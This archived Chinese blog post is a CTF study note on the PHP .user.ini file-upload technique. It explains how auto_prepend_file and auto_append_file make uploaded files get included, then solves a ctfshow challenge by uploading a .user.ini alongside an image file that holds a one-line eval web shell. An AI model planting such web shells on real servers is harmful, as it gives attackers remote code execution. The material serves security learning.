---
title: .user.ini文件上传知识点
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2025/05/27/user-ini%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E7%9F%A5%E8%AF%86%E7%82%B9
published_at: '2025-05-27'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
summary: 说在前面 最近有实验室的小朋友做文件上传的题目，对这个点没有理太清楚 所以我来详细整理一下，顺便当做自己复习了 […]
license: 版权归原作者所有
content_hash: sha256:8b45ae1624a984a255bff1a883d5abd60883a7eee7ddab9c03c57fbc93cd8c0e
---

> **原文标题**：.user.ini文件上传知识点
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2025/05/27/user-ini%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E7%9F%A5%E8%AF%86%E7%82%B9>
> **发布日期**：2025-05-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 说在前面

最近有实验室的小朋友做文件上传的题目，对这个点没有理太清楚

所以我来详细整理一下，顺便当做自己复习了

# .user.ini文件

先来看看官方手册的解释

![](./images/01.webp)

`.user.ini` 是 PHP 为 **非 CGI 模式（主要是 FastCGI）** 提供的一种**目录级配置文件机制**，用于设置当前目录及其子目录的 PHP 配置项

`.user.ini` 允许你在项目目录中**局部修改 PHP 配置**

可以看到是说对每个目录的ini文件配置，也就是常说的，对所在目录的ini配置

仅可以被fastcgi sapi/cgi进行处理，其中大部分网站都会用fastcgi，可以理解它是提供web服务器一种api，同时apache/nginx/iis这些服务器会依靠这种api来运行的

官方文档中可以看到并不是对任何php配置都能使用`.user.ini`进行更改的

由于php处于安全性和对权限管理的考虑，分出了四种INI模式（INI 模式是 PHP 为每一个配置项定义的“修改权限范围”）

| 模式名 | 意思 | 能修改位置 |
| --- | --- | --- |
| `INI_SYSTEM` | **系统级配置**，安全敏感，**只能在 php.ini** | `php.ini`, `httpd.conf` |
| `INI_PERDIR` | **目录级配置**，可在 `.htaccess` / `.user.ini` | 适合 Apache / Nginx 配置 |
| `INI_USER` | **用户级配置**，可在 `ini_set()` 脚本内设置 | 脚本内部、`.user.ini`、注册表 |
| `INI_ALL` | **全范围可设置**，可在任何地方 | 最灵活，几乎无限制 |

从列表可以看出`.user.ini`除了`INI_SYSTEM`模式下的配置项不可改外，其他的三种都可以

[php.ini配置选项列表](https://www.php.net/manual/zh/ini.list.php)

从这看就一目了然了

其中对于文件上传，我们常用到的更改就是这两个

![](./images/02.webp)

即会包含和运行文件

```
//.user.ini
​
auto_prepend_file=shell.php
auto_append_file=shell.php
```

总结一下关于此类型的文件上传类型流程

一般首先是上传`.user.ini`文件，其中通过修改那两个配置项来使得我们后续要上传的文件可以被包含和执行

但是注意仅仅是对当前目录下修改的配置可用

# 例题

简单拿ctfshow的第153题为例子吧

就是考最简单的`.user.ini`

就是单纯准备的这俩

![](./images/03.webp)

```
//.user.ini
auto_append_file=1.png
​
//1,png
<?php eval($_POST[1]);?>
```

注意是在`/upload`路径下生效的，所以我们转到此路径

![](./images/04.webp)

flag在源码里

![](./images/05.png)
